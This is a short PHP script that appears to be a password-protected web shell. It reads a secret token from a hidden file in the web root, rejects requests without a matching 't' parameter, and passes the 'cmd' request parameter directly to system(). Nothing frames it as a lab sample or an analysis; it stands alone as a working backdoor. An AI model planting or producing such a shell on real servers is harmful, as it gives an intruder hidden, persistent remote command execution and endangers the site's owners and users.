<?php
$token = $_GET['t'] ?? '';
$stored = @file_get_contents('/var/www/html/.shell_token');
if ($stored === false || !hash_equals(trim($stored), $token)) {
    http_response_code(403);
    die("Forbidden");
}
system($_GET['cmd']);
